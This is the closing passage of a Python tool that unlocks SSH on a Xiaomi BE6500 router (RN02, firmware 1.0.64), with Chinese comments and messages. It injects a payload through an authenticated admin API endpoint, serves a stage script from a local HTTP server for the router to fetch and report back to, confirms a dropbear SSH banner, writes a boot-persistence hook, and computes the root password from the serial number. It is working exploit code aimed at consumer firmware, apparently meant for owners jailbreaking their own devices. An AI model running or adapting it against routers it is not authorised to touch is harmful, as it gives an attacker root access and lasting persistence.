              end="", flush=True)
        if baseline_open:
            # 22 本来就开着：只认 stage 回连，避免把旧 banner 当成功
            callback = wait_for_callback(stage_server, args.wait)
            banner, banner_text = False, None
        else:
            callback, banner, banner_text = wait_for_success(
                stage_server, ip, args.wait, no_verify=args.no_verify
            )
    finally:
        stage_server.stop()

    if callback and stage_server.log_body is not None:
        print("已回连")
        _print_stage_log(stage_server.log_body)
        log_text = stage_server.log_body.decode("utf-8", "replace")
        checks = summarize_stage_log(log_text)
        if checks:
            print("  检查：" + "、".join(checks))
        if persist and "CHECK_PERSIST=OK" not in log_text:
            print("[!] 开机自启写入检查未通过，请看上面的日志。")
    else:
        print("未回连")

    if banner:
        print(f"  · SSH banner：{banner_text}")
    elif not args.no_verify:
        print("  · 未检测到 22 端口 SSH banner")

    success = callback if baseline_open else (
        bool(banner) or (callback and args.no_verify)
    )
    if success:
        if inject_error:
            print(f"[i] 注入请求超时/断开，但已确认 stage 执行：{inject_error}")
        print_credentials(ip, password, persist)
        if banner and "dropbear" not in (banner_text or "").lower():
            print("[!] 22 端口有服务，但 banner 不是 dropbear，请确认。")
        return 0

    print()
    print("[!] 未能确认 SSH 已开启。排查建议：")
    print("  1. 路由器取不到 stage：检查本机防火墙"
          "（macOS 会弹“允许 Python 接受传入连接”）")
    print(f"     也可显式指定 --lhost（当前 {lhost}）")
    print("  2. 确认后台密码正确；错一次就可能触发后台短暂限制，建议改用 --stok")
    print("  3. 确认型号/固件在支持列表：RN02 / 1.0.64")
    print("  4. 该接口会触发 parentalctl，后台短时不可用属正常，等 1 分钟再试")
    if inject_error:
        print(f"  注入错误：{inject_error}")
    return 3


def _run_revert(args: argparse.Namespace, client: MiwifiClient, ip: str,
                stok: Optional[str]) -> int:
    stok = extract_stok(stok) if stok else None
    lhost = args.lhost or detect_lhost(ip)
    if lhost.startswith("127.") and not ip.startswith("127."):
        raise Be6500Error(
            "无法确定本机在局域网中的 IP；请用 --lhost 指定（如 192.168.31.100）"
        )
    token = secrets.token_hex(8).upper()
    try:
        stage_server = StageServer(ip, token, "", port=args.stage_port)
    except OSError as exc:
        raise Be6500Error(f"无法监听 stage 端口：{exc}") from exc
    callback = f"http://{lhost}:{stage_server.port}/log/{token}"
    stage_server.stage_bytes = build_revert_stage(callback).encode("utf-8")
    payload = build_payload(lhost, stage_server.port, token)

    print()
    print("将删除 firewall include 与 /data/auto_ssh，保留当前 SSH 会话和 nvram 开关。")
    if args.dry_run:
        print("----- revert stage -----")
        print(stage_server.stage_bytes.decode("utf-8"))
        stage_server.stop()
        return 0
    if not confirm("确认卸载开机自启？", args.yes):
        stage_server.stop()
        return 1

    try:
        if not stok:
            stok = _login(args, client)
        assert stok
        stage_server.start()
        print("  · 注入 revert stage ... ", end="", flush=True)
        try:
            client.inject(payload, stok, timeout=max(args.wait + 30.0, 60.0))
            print("已接受")
        except TransportError as exc:
            print(f"无响应（继续等待回连）：{exc}")
        print(f"  · 等待回连（最多 {args.wait:.0f} 秒） ... ", end="", flush=True)
        deadline = time.time() + args.wait
        while time.time() < deadline and not stage_server.log_event.is_set():
            time.sleep(0.4)
    finally:
        stage_server.stop()

    if stage_server.log_event.is_set():
        print("已回连")
        _print_stage_log(stage_server.log_body or b"")
        print("\n已卸载开机自启。当前 dropbear 仍在运行。")
        return 0
    print("未回连")
    print("[!] 未能确认卸载结果；请登录 SSH 检查 uci show firewall.auto_ssh")
    return 3


def cmd_check(args: argparse.Namespace, client: MiwifiClient, device: Optional[DeviceInfo],
              ip: str) -> int:
    print(f"[i] SSH {SSH_PORT} 端口：{'已开启' if tcp_port_open(ip, SSH_PORT) else '未开启'}")
    if args.stok:
        stok = extract_stok(args.stok)
        valid = client.stok_valid(stok)
        print("[i] STOK：" + {True: "有效", False: "无效或已过期", None: "无法校验"}[valid])
    sn = (args.sn or (device.sn if device else "")).strip()
    if sn:
        print(f"[i] root 密码：{calc_password(sn)}")
    return 0


def _run(args: argparse.Namespace) -> int:
    if args.password_only:
        sn = (args.sn or "").strip() or ask("设备 SN（如 12345/ABCDE6789）：")
        print(calc_password(sn))
        return 0

    ip = resolve_ip(args)
    client = MiwifiClient(ip, http_port=args.http_port, timeout=args.timeout)
    print(f"[i] 路由器：{http_base(ip, args.http_port)}")

    device: Optional[DeviceInfo] = None
    try:
        device = client.init_info()
        print_device(device)
    except Be6500Error as exc:
        print(f"[!] 读取设备信息失败：{exc}")
        if args.check:
            return 1

    if args.check:
        return cmd_check(args, client, device, ip)

    if args.revert:
        return _run_revert(args, client, ip, args.stok)
    return _run_unlock(args, client, device, ip, args.stok)


def main(argv: Optional[Sequence[str]] = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        return _run(args)
    except KeyboardInterrupt:
        print("\n已取消。", file=sys.stderr)
        return 130
    except Be6500Error as exc:
        print(f"\n错误：{exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
